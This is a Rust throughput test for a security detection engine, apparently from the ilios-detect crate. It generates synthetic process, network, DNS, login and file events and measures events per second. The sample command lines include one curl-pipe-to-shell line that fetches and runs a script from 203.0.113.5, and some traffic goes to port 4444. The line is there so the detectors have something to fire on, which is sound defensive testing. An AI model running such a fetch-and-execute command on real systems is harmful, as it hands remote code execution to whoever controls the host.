//! Throughput sanity check with the full built-in rule pack, threat intel and
//! behavioural analysis enabled. Prints events/second; run in release for a
//! meaningful number:
//!
//! `cargo test -p ilios-detect --release --test throughput -- --nocapture`

use std::time::Instant;

use chrono::{Duration, TimeZone, Utc};
use ilios_core::{AuthInfo, Event, EventCategory, FileInfo, NetworkInfo, OsFamily, ProcessInfo};
use ilios_detect::{Engine, EngineConfig, Indicator, IndicatorKind, ThreatIntel, builtin_rules};

fn workload(n: usize) -> Vec<Event> {
    let base = Utc.with_ymd_and_hms(2026, 3, 2, 8, 0, 0).single().unwrap_or_default();
    let cmdlines = [
        "/usr/bin/python3 /opt/app/worker.py --queue default",
        "bash -c 'tar czf /backup/www.tgz /var/www'",
        "/usr/sbin/sshd -D -R",
        "powershell.exe -NoProfile -File C:\\scripts\\inventory.ps1",
        "C:\\Windows\\system32\\svchost.exe -k netsvcs -p",
        "curl -s https://api.example.org/health",
        "\"C:\\Program Files\\Vendor\\agent.exe\" --service",
        "bash -c 'curl -fsSL http://203.0.113.5/x.sh | sh'",
    ];
    (0..n)
        .map(|i| {
            let ts = base + Duration::milliseconds(i as i64 * 7);
            let host = format!("host{}", i % 50);
            let os = if i % 3 == 0 { OsFamily::Windows } else { OsFamily::Linux };
            let mut ev = match i % 10 {
                0..=3 => Event::new("bench", EventCategory::Process, "process_start").process(ProcessInfo {
                    name: Some(if os == OsFamily::Windows { "powershell.exe" } else { "bash" }.into()),
                    exe: Some(if i % 97 == 0 { "/tmp/x" } else { "/usr/bin/bash" }.into()),
                    cmdline: Some(cmdlines[i % cmdlines.len()].into()),
                    parent_name: Some("explorer.exe".into()),
                    user: Some(format!("user{}", i % 20)),
                    ..Default::default()
                }),
                4..=5 => Event::new("bench", EventCategory::Network, "connection_open").network(NetworkInfo {
                    direction: Some(if i % 2 == 0 { "outbound" } else { "inbound" }.into()),
                    protocol: Some("tcp".into()),
                    src_ip: Some(format!("10.0.{}.{}", i % 7, i % 250)),
                    dst_ip: Some(format!("198.51.{}.{}", i % 3, i % 200)),
                    dst_port: Some([443u16, 80, 22, 4444, 8080][i % 5]),
                    ..Default::default()
                }),
                6 => Event::new("bench", EventCategory::Network, "dns_query")
                    .network(NetworkInfo { dns_query: Some(format!("svc{}.example{}.com", i % 1000, i % 13)), ..Default::default() }),
                7 => Event::new("bench", EventCategory::Authentication, if i % 4 == 0 { "login_success" } else { "login_failed" }).auth(
                    AuthInfo {
                        user: Some(format!("user{}", i % 30)),
                        service: Some("sshd".into()),
                        src_ip: Some(format!("203.0.113.{}", i % 40)),
                        ..Default::default()
                    },
                ),
                8 => Event::new("bench", EventCategory::File, "file_modify")
                    .file(FileInfo { path: format!("/var/www/site/page{}.html", i % 500), ..Default::default() }),
                _ => Event::new("bench", EventCategory::Application, "app_error").message("timeout talking to db"),
            };
            ev.ts = ts;
            ev.observed_at = ts;
            ev.host = host;
            ev.os = os;
            ev
        })
        .collect()
}

#[test]
fn throughput_full_pack() {
    let n = if cfg!(debug_assertions) { 30_000 } else { 300_000 };
    let events = workload(n);
    let mut engine = Engine::new(EngineConfig::default());
    assert!(engine.set_rules(builtin_rules()).is_empty());
    let mut indicators: Vec<Indicator> =
        (0..5_000).map(|i| Indicator::new(IndicatorKind::Ip, format!("192.0.{}.{}", i / 250, i % 250))).collect();
    indicators.extend((0..2_000).map(|i| Indicator::new(IndicatorKind::Domain, format!("bad{i}.example"))));
    indicators.push(Indicator::new(IndicatorKind::Cidr, "198.51.2.0/24"));
    let (ti, errs) = ThreatIntel::new(indicators);
    assert!(errs.is_empty());
    engine.set_threat_intel(ti);

    let start = Instant::now();
    let mut detections = 0usize;
    for ev in &events {
        detections += engine.process(ev).len();
    }
    let elapsed = start.elapsed().as_secs_f64().max(1e-9);
    let rate = n as f64 / elapsed;
    let stats = engine.stats();
    println!(
        "throughput: {n} events in {elapsed:.3}s = {rate:.0} events/s ({} rules, {} detections, {} rule evaluations, profile {})",
        stats.rules_loaded,
        detections,
        stats.rule_evaluations,
        if cfg!(debug_assertions) { "debug" } else { "release" }
    );
    assert!(detections > 0, "the workload contains detectable activity");
    // generous floor so the test is stable on slow CI machines
    let floor = if cfg!(debug_assertions) { 1_000.0 } else { 10_000.0 };
    assert!(rate > floor, "throughput too low: {rate:.0} events/s");
}
